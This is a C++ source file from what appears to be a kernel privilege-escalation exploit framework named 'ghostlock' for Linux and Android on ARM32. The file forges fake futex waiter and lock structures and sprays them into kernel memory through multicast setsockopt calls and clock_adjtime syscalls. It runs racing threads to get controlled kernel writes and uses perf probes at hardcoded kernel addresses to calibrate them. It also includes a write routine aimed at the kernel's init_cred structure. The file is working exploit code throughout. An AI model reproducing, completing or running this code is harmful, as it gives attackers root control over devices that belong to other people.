#include <netinet/in.h>
#include <ctime>
#include <unistd.h>

#if defined(__clang__)
#pragma clang diagnostic ignored "-Wvla-cxx-extension"
#endif

#include "common.h"
#include "memory/payload_builder.h"
#include "route/route_status.h"
#include "session/exploit_session.hpp"
#include "kernel/target.h"
#include "support/decls.hpp"

#if defined(GHOSTLOCK_ARM32) && (defined(GHOSTLOCK_DIAG_WATCH_STAMP) || defined(GHOSTLOCK_DIAG_STACK_PROBE))
#include <linux/perf_event.h>
#include <linux/hw_breakpoint.h>
#include <sys/ioctl.h>
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_STACK_PROBE)
#include <sys/mman.h>
#endif

using namespace ghostlock;

#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_STACK_PROBE)
namespace {
    constexpr size_t kStackPerfPage = 4096;
    constexpr size_t kStackPerfDataSize = 128 * kStackPerfPage;
    int stack_perf_fd = -1;
    unsigned char *stack_perf_mapping = nullptr;
}
#endif

namespace ghostlock::route {
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_STACK_PROBE)
    void multicast_stack_probe_begin() {
        perf_event_attr attr{};
        attr.type = PERF_TYPE_SOFTWARE;
        attr.size = sizeof(attr);
        attr.config = PERF_COUNT_SW_CPU_CLOCK;
        attr.sample_period = 1000;
        attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
        attr.sample_regs_intr = (1ULL << 16) - 1;
        attr.wakeup_events = 1;
        attr.disabled = 1;
        attr.exclude_user = 1;
        attr.exclude_idle = 1;
        attr.exclude_hv = 1;
        stack_perf_fd = static_cast<int>(syscall(
            __NR_perf_event_open, &attr, 0, -1, -1, 0));
        if (stack_perf_fd < 0) {
            pr_warning("stack perf open failed errno=%d\n", errno);
            return;
        }
        stack_perf_mapping = static_cast<unsigned char *>(mmap(
            nullptr, kStackPerfPage + kStackPerfDataSize,
            PROT_READ | PROT_WRITE, MAP_SHARED, stack_perf_fd, 0));
        if (stack_perf_mapping == MAP_FAILED) {
            stack_perf_mapping = nullptr;
            close(stack_perf_fd);
            stack_perf_fd = -1;
            pr_warning("stack perf mmap failed errno=%d\n", errno);
            return;
        }
        if (ioctl(stack_perf_fd, PERF_EVENT_IOC_ENABLE, 0) != 0)
            pr_warning("stack perf enable failed errno=%d\n", errno);
    }

    void multicast_stack_probe_sample(int fd) {
        if (stack_perf_fd < 0 || !stack_perf_mapping) return;
        auto *meta = reinterpret_cast<perf_event_mmap_page *>(stack_perf_mapping);
        (void) ioctl(stack_perf_fd, PERF_EVENT_IOC_DISABLE, 0);
        const uint64_t early_head = meta->data_head;
        __sync_synchronize();
        uint64_t early_tail = meta->data_tail;
        unsigned char *early_data = stack_perf_mapping +
            (meta->data_offset ? static_cast<size_t>(meta->data_offset) : kStackPerfPage);
        pr_info("stack early head=%llu tail=%llu\n",
                static_cast<unsigned long long>(early_head),
                static_cast<unsigned long long>(early_tail));
        unsigned early_printed = 0;
        while (early_tail < early_head && early_printed < 128) {
            auto *event = reinterpret_cast<perf_event_header *>(
                early_data + (early_tail % kStackPerfDataSize));
            if (event->size < sizeof(*event)) break;
            if (event->type == PERF_RECORD_SAMPLE) {
                const unsigned char *cursor =
                    reinterpret_cast<const unsigned char *>(event) + sizeof(*event);
                uint64_t ip = 0;
                uint64_t abi = 0;
                memcpy(&ip, cursor, sizeof(ip));
                cursor += sizeof(ip);
                memcpy(&abi, cursor, sizeof(abi));
                cursor += sizeof(abi);
                if (ip >= 0xc019c2c0ULL && ip < 0xc019c520ULL &&
                    (abi == 1 || abi == 2)) {
                    uint64_t regs[16] = {};
                    memcpy(regs, cursor, sizeof(regs));
                    pr_info("remove sample ip=%08llx sp=%08llx r0=%08llx "
                            "r4=%08llx r5=%08llx r6=%08llx\n",
                            static_cast<unsigned long long>(ip),
                            static_cast<unsigned long long>(regs[13]),
                            static_cast<unsigned long long>(regs[0]),
                            static_cast<unsigned long long>(regs[4]),
                            static_cast<unsigned long long>(regs[5]),
                            static_cast<unsigned long long>(regs[6]));
                    ++early_printed;
                }
            }
            early_tail += event->size;
        }
        meta->data_tail = early_tail;
        (void) ioctl(stack_perf_fd, PERF_EVENT_IOC_RESET, 0);
        (void) ioctl(stack_perf_fd, PERF_EVENT_IOC_ENABLE, 0);
        unsigned char probe[260] = {};
        const uint16_t family = AF_UNSPEC;
        memcpy(probe + 4, &family, sizeof(family));
        for (unsigned iteration = 0; iteration < 2000; ++iteration)
            (void) setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE,
                              probe, sizeof(probe));
        (void) ioctl(stack_perf_fd, PERF_EVENT_IOC_DISABLE, 0);
        const uint64_t head = meta->data_head;
        __sync_synchronize();
        uint64_t tail = meta->data_tail;
        const size_t data_offset = meta->data_offset
            ? static_cast<size_t>(meta->data_offset) : kStackPerfPage;
        unsigned char *data = stack_perf_mapping + data_offset;
        pr_info("stack perf head=%llu tail=%llu\n",
                static_cast<unsigned long long>(head),
                static_cast<unsigned long long>(tail));
        unsigned printed = 0;
        while (tail < head && printed < 256) {
            auto *event = reinterpret_cast<perf_event_header *>(
                data + (tail % kStackPerfDataSize));
            if (event->size < sizeof(*event)) break;
            if (event->type == PERF_RECORD_SAMPLE) {
                const unsigned char *cursor =
                    reinterpret_cast<const unsigned char *>(event) + sizeof(*event);
                uint64_t ip = 0;
                uint64_t abi = 0;
                memcpy(&ip, cursor, sizeof(ip));
                cursor += sizeof(ip);
                memcpy(&abi, cursor, sizeof(abi));
                cursor += sizeof(abi);
                const bool remove_waiter = ip >= 0xc019c2c0ULL && ip < 0xc019c520ULL;
                const bool group_copy = ip >= 0xc0e5b148ULL && ip < 0xc0e5b1c4ULL;
                if ((remove_waiter || group_copy) && (abi == 1 || abi == 2)) {
                    uint64_t regs[16] = {};
                    memcpy(regs, cursor, sizeof(regs));
                    pr_info("stack sample ip=%08llx sp=%08llx r0=%08llx r4=%08llx "
                            "r5=%08llx r6=%08llx group=%08llx\n",
                            static_cast<unsigned long long>(ip),
                            static_cast<unsigned long long>(regs[13]),
                            static_cast<unsigned long long>(regs[0]),
                            static_cast<unsigned long long>(regs[4]),
                            static_cast<unsigned long long>(regs[5]),
                            static_cast<unsigned long long>(regs[6]),
                            static_cast<unsigned long long>(regs[13] + 0x24));
                    ++printed;
                }
            }
            tail += event->size;
        }
        meta->data_tail = tail;
        munmap(stack_perf_mapping, kStackPerfPage + kStackPerfDataSize);
        close(stack_perf_fd);
        stack_perf_mapping = nullptr;
        stack_perf_fd = -1;
    }
#endif
    route::RouteStatus do_kernel5_fake_lock_route(const memory::WriteRequest *request) {
        (void) request;
        route::RouteStatus status = {.code = ROUTE_RETRYABLE};
        profile::MulticastWaiterLayout layout =
                session::g_exploit_session.profile.multicast_layout();
        /* Absent geometry (e.g. an underivable waiter_off) is a hard refusal:
         * one-shot multicast must never guess a landing. */
        if (!layout.buffer_size || !layout.waiter_offset || !layout.task_offset ||
            !layout.lock_offset) {
            status.step = 58;
            status.error_number = EINVAL;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            pr_warning("multicast geometry incomplete (waiter_off not provided)\n");
            return status;
        }
        const size_t stamp_size = *layout.buffer_size;
        /* VLA size comes from the validated profile geometry; the encode step
     * rejects an undersized buffer before any indexed write. */
    __extension__ unsigned char stamp[stamp_size]; // NOLINT(clang-analyzer-core.VLASize)
        memset(stamp, 0, sizeof(stamp));
        if (!memory::encode_multicast_waiter(
            {reinterpret_cast<std::byte *>(stamp), stamp_size},
            static_cast<size_t>(*layout.waiter_offset), *layout.task_offset,
            *layout.lock_offset,
            (session::g_exploit_session.heap.current.fake_task), (session::g_exploit_session.heap.current.fake_lock))) {
            status.step = 59;
            status.error_number = EOVERFLOW;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            pr_warning("multicast byte injection rejected: waiter=%zu task=%zu "
                       "lock=%zu buffer=%zu\n", static_cast<size_t>(*layout.waiter_offset),
                       static_cast<size_t>(*layout.task_offset),
                       static_cast<size_t>(*layout.lock_offset), stamp_size);
            return status;
        }
        uint16_t family = AF_UNSPEC;
#if defined(GHOSTLOCK_ARM32)
#if defined(GHOSTLOCK_DIAG_STAMP_PI_TREE)
        const uint32_t tree_parent = 1;
        const uint32_t tree_zero = 0;
        const uint32_t pi_parent = request->preserve_child
            ? static_cast<uint32_t>(session::g_exploit_session.heap.current.fake_right)
            : static_cast<uint32_t>(session::g_exploit_session.heap.current.fake_parent);
        const uint32_t pi_right = request->preserve_child
            ? 0U : static_cast<uint32_t>(session::g_exploit_session.heap.current.fake_right);
        const uint32_t pi_left = request->preserve_child
            ? static_cast<uint32_t>(request->target)
            : static_cast<uint32_t>(session::g_exploit_session.heap.current.fake_left);
        unsigned char *const ghost = stamp + *layout.waiter_offset;
        memcpy(ghost + 0x00, &tree_parent, sizeof(tree_parent));
        memcpy(ghost + 0x04, &tree_zero, sizeof(tree_zero));
        memcpy(ghost + 0x08, &tree_zero, sizeof(tree_zero));
        memcpy(ghost + 0x0c, &pi_parent, sizeof(pi_parent));
        memcpy(ghost + 0x10, &pi_right, sizeof(pi_right));
        memcpy(ghost + 0x14, &pi_left, sizeof(pi_left));
#if defined(GHOSTLOCK_DIAG_TREE_WRITE)
        memcpy(ghost + 0x00, ghost + 0x0c, 0x0c);
#if defined(GHOSTLOCK_DIAG_INVALID_TREE)
        const uint32_t invalid_left = 0x1f;
        memcpy(ghost + 0x08, &invalid_left, sizeof(invalid_left));
#endif
#endif
#endif
#if defined(GHOSTLOCK_DIAG_ZERO_LOCK)
        const uint32_t zero_lock = 0;
        memcpy(stamp + *layout.waiter_offset + *layout.lock_offset,
               &zero_lock, sizeof(zero_lock));
#endif
#if defined(GHOSTLOCK_DIAG_PROBE_LANDING)
        const uint32_t matching_prio = 121;
        memcpy(stamp + *layout.waiter_offset + 0x20,
               &matching_prio, sizeof(matching_prio));
#endif
        memcpy(stamp + 4, &family, sizeof(family));
#else
        memcpy(stamp + 8, &family, sizeof(family));
#endif

        int32_t fd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        if (fd < 0) {
            status.step = 60;
            status.error_number = errno;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            return status;
        }
        session::g_exploit_session.race.consumer_calls.store(0);
        session::g_exploit_session.race.consumer_success.store(0);
        session::g_exploit_session.race.consumer_stop.store(0);
        session::g_exploit_session.race.route_delay_usec.store(0);
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_ADJTIME_WALKSAFE)
        /* A.291 syscall 405 resolves to sys_clock_adjtime (0xc01d8640).
         * ARM32 syscall entry + push 0x20 + frame 0xd8 places the timex at
         * stack_top-0x150; the futex ghost is at stack_top-0x140. Run90's
         * fingerprint independently proved waiter->lock == buf[11], hence
         * waiter word zero == buf[4]. */
        constexpr size_t kAdjtimeWords = 52;
        constexpr size_t kWaiterWord = 4;
        uint32_t adjtime_buffer[kAdjtimeWords] = {};
        adjtime_buffer[kWaiterWord + 0] = static_cast<uint32_t>(
            session::g_exploit_session.heap.current.fake_parent);
        adjtime_buffer[kWaiterWord + 1] = static_cast<uint32_t>(
            session::g_exploit_session.heap.current.fake_right);
        adjtime_buffer[kWaiterWord + 2] = static_cast<uint32_t>(
            session::g_exploit_session.heap.current.fake_left);
        adjtime_buffer[kWaiterWord + 6] = static_cast<uint32_t>(
            ghostlock::profile::slide_init_task());
        adjtime_buffer[kWaiterWord + 7] = static_cast<uint32_t>(
            session::g_exploit_session.heap.current.fake_lock);
        adjtime_buffer[kWaiterWord + 8] = 0;
#if defined(GHOSTLOCK_DIAG_ADJTIME_PATTERN)
        for (size_t word = 0; word < kAdjtimeWords; ++word)
            adjtime_buffer[word] = static_cast<uint32_t>(0x100 + 4 * word);
#elif defined(GHOSTLOCK_DIAG_INVALID_TREE)
        adjtime_buffer[kWaiterWord + 3] = 0x1c;
        adjtime_buffer[kWaiterWord + 4] = 0;
        adjtime_buffer[kWaiterWord + 5] = 0;
#endif
        errno = 0;
        const long calibration = syscall(405, 12345, adjtime_buffer);
        const int calibration_errno = errno;
        pr_info("ARM32 adjtime calibration=%ld errno=%d wbase=%zu "
                "W=%08x V=%08x lock=%08x\n",
                calibration, calibration_errno, kWaiterWord,
                adjtime_buffer[kWaiterWord], adjtime_buffer[kWaiterWord + 1],
                adjtime_buffer[kWaiterWord + 7]);
        if (calibration == 0 || calibration_errno == ENOSYS) {
            close(fd);
            status.step = 65;
            status.error_number = calibration_errno;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            return status;
        }
        session::g_exploit_session.race.consumer_sync.store(0);
        /* Do not arm first and publish readiness from inside the hot loop. The
         * calibration log above may have replaced the ghost with a write frame;
         * complete a dense adjtime-only warm-up while the consumer is still
         * disarmed, then publish one release that lets it punch. */
        for (uint32_t warm = 0; warm < 64; ++warm)
            (void) syscall(405, 12345, adjtime_buffer);
        std::atomic_thread_fence(std::memory_order_seq_cst);
        session::g_exploit_session.race.consumer_sync.store(1);
        session::g_exploit_session.race.consumer_go.store(1);
        for (uint32_t iteration = 0;
             iteration < 4000000 &&
             session::g_exploit_session.race.consumer_go.load() == 1;
             ++iteration) {
            (void) syscall(405, 12345, adjtime_buffer);
            if (session::g_exploit_session.race.consumer_success.load() > 0)
                break;
        }
        session::g_exploit_session.race.consumer_go.store(0);
        std::atomic_thread_fence(std::memory_order_seq_cst);
        for (uint32_t drain = 0;
             drain < 40000 &&
             session::g_exploit_session.race.consumer_inflight.load();
             ++drain)
            (void) syscall(405, 12345, adjtime_buffer);
        pr_info("ARM32 adjtime drained calls=%d success=%d errno=%d\n",
                session::g_exploit_session.race.consumer_calls.load(),
                session::g_exploit_session.race.consumer_success.load(), errno);
        close(fd);
        status.userspace_clean = 1;
        status.kernel_disarmed = 1;
        if (session::g_exploit_session.race.consumer_success.load() > 0) {
            status.step = 0;
            status.error_number = 0;
            status.code = ROUTE_OK;
        } else {
            status.step = 66;
            status.error_number = errno;
            status.code = ROUTE_FALLBACK_SAFE;
        }
        return status;
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_STACK_PROBE)
        multicast_stack_probe_sample(fd);
        close(fd);
        status.step = 0;
        status.error_number = 0;
        status.userspace_clean = 1;
        status.kernel_disarmed = 1;
        status.code = ROUTE_OK;
        return status;
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_WATCH_STAMP)
        struct perf_event_attr watch_attr{};
        watch_attr.type = PERF_TYPE_BREAKPOINT;
        watch_attr.size = sizeof(watch_attr);
        watch_attr.bp_type = HW_BREAKPOINT_R;
        watch_attr.bp_addr = reinterpret_cast<uintptr_t>(
            stamp + *layout.waiter_offset + 0x20);
        watch_attr.bp_len = 4;
        watch_attr.sample_period = 1;
        watch_attr.sample_type = PERF_SAMPLE_IP;
        watch_attr.wakeup_events = 1;
        watch_attr.disabled = 1;
        watch_attr.exclude_hv = 1;
        const int32_t watch_fd = static_cast<int32_t>(syscall(
            __NR_perf_event_open, &watch_attr, 0, -1, -1, 0));
        if (watch_fd < 0) {
            status.step = 62;
            status.error_number = errno;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            close(fd);
            return status;
        }
        session::g_exploit_session.race.diagnostic_watch_fd.store(watch_fd);
        session::g_exploit_session.race.consumer_go.store(1);
        for (int32_t spin = 0; spin < 100000000 &&
                           session::g_exploit_session.race.consumer_sync.load() == 0;
             ++spin)
            __asm__ volatile ("yield" ::: "memory");
        if (session::g_exploit_session.race.consumer_sync.load() != 1 ||
            ioctl(watch_fd, PERF_EVENT_IOC_ENABLE, 0) != 0) {
            status.step = 63;
            status.error_number = errno ? errno : ETIMEDOUT;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            session::g_exploit_session.race.consumer_go.store(0);
            close(watch_fd);
            close(fd);
            return status;
        }
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_PREARM_CONSUMER)
        session::g_exploit_session.race.consumer_go.store(1);
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_RESIDENT_SEQUENCE)
        unsigned char initial_stamp[260] = {};
        if (!memory::encode_multicast_waiter(
                {reinterpret_cast<std::byte *>(initial_stamp), sizeof(initial_stamp)},
                static_cast<size_t>(*layout.waiter_offset), *layout.task_offset,
                *layout.lock_offset,
                session::g_exploit_session.heap.current.fake_task,
                session::g_exploit_session.heap.current.fake_lock)) {
            close(fd);
            status.step = 64;
            status.error_number = EOVERFLOW;
            status.userspace_clean = 1;
            status.kernel_disarmed = 1;
            status.code = ROUTE_FALLBACK_SAFE;
            return status;
        }
        memcpy(initial_stamp + 4, &family, sizeof(family));
        const uint32_t initial_prio = 120;
        memcpy(initial_stamp + *layout.waiter_offset + 0x20,
               &initial_prio, sizeof(initial_prio));
        errno = 0;
        const int32_t initial_ret = setsockopt(
            fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, initial_stamp,
            static_cast<socklen_t>(sizeof(initial_stamp)));
        pr_info("ARM32 resident initial stamp=%d errno=%d before adjust\n",
                initial_ret, errno);
        session::g_exploit_session.race.consumer_sync.store(1);
        session::g_exploit_session.race.consumer_go.store(0);
        while (session::g_exploit_session.race.consumer_go.load() != 1)
            __asm__ volatile ("yield" ::: "memory");
        usleep(50000);
#endif
        errno = 0;
        int32_t stamp_result =
                setsockopt(fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp, (socklen_t) sizeof(stamp));
        status.step = 61;
        status.error_number = errno;
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_RESIDENT_SEQUENCE)
        session::g_exploit_session.race.consumer_sync.store(2);
        session::g_exploit_session.race.consumer_go.store(0);
        while (session::g_exploit_session.race.consumer_go.load() != 2)
            __asm__ volatile ("yield" ::: "memory");
#elif defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_SELF_CONSUME)
#if defined(GHOSTLOCK_DIAG_RESTAMP)
        errno = 0;
        const int32_t restamp_result = setsockopt(
            fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp,
            static_cast<socklen_t>(sizeof(stamp)));
        pr_info("ARM32 diagnostic pre-self restamp ret=%d errno=%d\n",
                restamp_result, errno);
#endif
        const long self_ret = support::sched_setattr_tid(
            static_cast<int32_t>(syscall(SYS_gettid)), 1);
        pr_info("ARM32 diagnostic self consume ret=%ld errno=%d\n", self_ret, errno);
        if (self_ret == 0)
            session::g_exploit_session.race.consumer_success.store(1);
#else
        session::g_exploit_session.race.consumer_go.store(1);
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_PREARM_CONSUMER)
        usleep(50000);
#endif
#if defined(GHOSTLOCK_ARM32) && (defined(GHOSTLOCK_DIAG_SELF_CONSUME) || defined(GHOSTLOCK_DIAG_PREARM_CONSUMER) || defined(GHOSTLOCK_DIAG_RESIDENT_SEQUENCE))
        const int32_t required_calls = 0;
#else
        const int32_t required_calls = session::g_exploit_session.profile.has_compact_waiter() ? 1 : 0;
#endif
        for (int32_t spin = 0; spin < 100000000 &&
                           session::g_exploit_session.race.consumer_calls.load() < required_calls; spin++)
            __asm__ volatile (


        "yield"
        ::: "memory");
        session::g_exploit_session.race.consumer_go.store(0);
        while (session::g_exploit_session.race.consumer_inflight.load())
            __asm__ volatile (


        "yield"
        ::: "memory");
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_TWO_PHASE_RESTAMP)
        errno = 0;
        stamp_result = setsockopt(
            fd, IPPROTO_IP, MCAST_BLOCK_SOURCE, stamp,
            static_cast<socklen_t>(sizeof(stamp)));
        pr_info("ARM32 diagnostic restamp ret=%d errno=%d calls=%d\n",
                stamp_result, errno,
                session::g_exploit_session.race.consumer_calls.load());
        session::g_exploit_session.race.consumer_go.store(2);
        for (int32_t spin = 0; spin < 100000000 &&
                           session::g_exploit_session.race.consumer_calls.load() < 2; ++spin)
            __asm__ volatile ("yield" ::: "memory");
        session::g_exploit_session.race.consumer_go.store(0);
        while (session::g_exploit_session.race.consumer_inflight.load())
            __asm__ volatile ("yield" ::: "memory");
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_WATCH_STAMP)
        ioctl(session::g_exploit_session.race.diagnostic_watch_fd.load(),
              PERF_EVENT_IOC_DISABLE, 0);
        close(session::g_exploit_session.race.diagnostic_watch_fd.load());
        session::g_exploit_session.race.diagnostic_watch_fd.store(-1);
#endif
        close(fd);
        status.userspace_clean = 1;
        status.kernel_disarmed = 1;
        if (stamp_result == 0 ||
            session::g_exploit_session.race.consumer_success.load() > 0) {
            status.step = 0;
            status.error_number = 0;
            status.code = ROUTE_OK;
        } else {
            status.code = ROUTE_FALLBACK_SAFE;
        }
        pr_info("multicast route status=%d clean=%d/%d step=%d errno=%d\n",
                status.code, status.userspace_clean, status.kernel_disarmed,
                status.step, status.error_number);
        return status;
    }

    /* Acquire every userspace resource owned by the TCP route. No PI consumer or
 * punch operation is armed until this function has completed successfully. */
} // namespace ghostlock::route

#if defined(__ANDROID__)
#include "race/threads.hpp"
#include "route/route_policy.hpp"

namespace ghostlock::route {
    /* MulticastPolicy route hooks (Batch 4). Declared in route_policy.hpp,
     * defined here because the implementations are Android-only. The one-shot
     * route keeps its own small stack frame in
     * do_kernel5_fake_lock_route() and shares only the pure payload encoding. */
    bool MulticastPolicy::w2_fast_repair_prebuild(
        session::ExploitSession &exploit_session) noexcept {
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) +
                kernel::RB_PARENT_WRITE_DELTA,
            memory::WriteMode::Zero, 1);
        (exploit_session.heap.current.base) =
                support::prepare_good_kernel_page(repair_request);
        if (!(exploit_session.heap.current.base) || !support::stash_prebuilt_page()) {
            pr_warning("W2 fast repair prebuild failed\n");
            support::discard_prebuilt_page();
            return false;
        }
        pr_info("W2 fast repair payload prebuilt\n");
        return true;
    }

    bool MulticastPolicy::w2_fast_repair_activate(
        session::ExploitSession &exploit_session) noexcept {
        if (!support::activate_prebuilt_page()) {
            pr_warning("W2 fast repair activation failed\n");
            return false;
        }
        const memory::WriteRequest repair_request = memory::WriteRequest::make(
            exploit_session.addresses.data_alias(
                exploit_session.addresses.init_cred_image_addr()) +
                kernel::RB_PARENT_WRITE_DELTA,
            memory::WriteMode::Zero, 1);
        pr_info("W2b: firing prebuilt init_cred+%zu repair\n",
                kernel::RB_PARENT_WRITE_DELTA);
        exploit_session.race.fast_repair.store(1);
        const Status repaired = race::run_main_route_threads(repair_request);
        exploit_session.race.fast_repair.store(0);
        if (!repaired) {
            pr_warning("W2 fast repair route failed\n");
            return false;
        }
        return true;
    }
} // namespace ghostlock::route
#endif
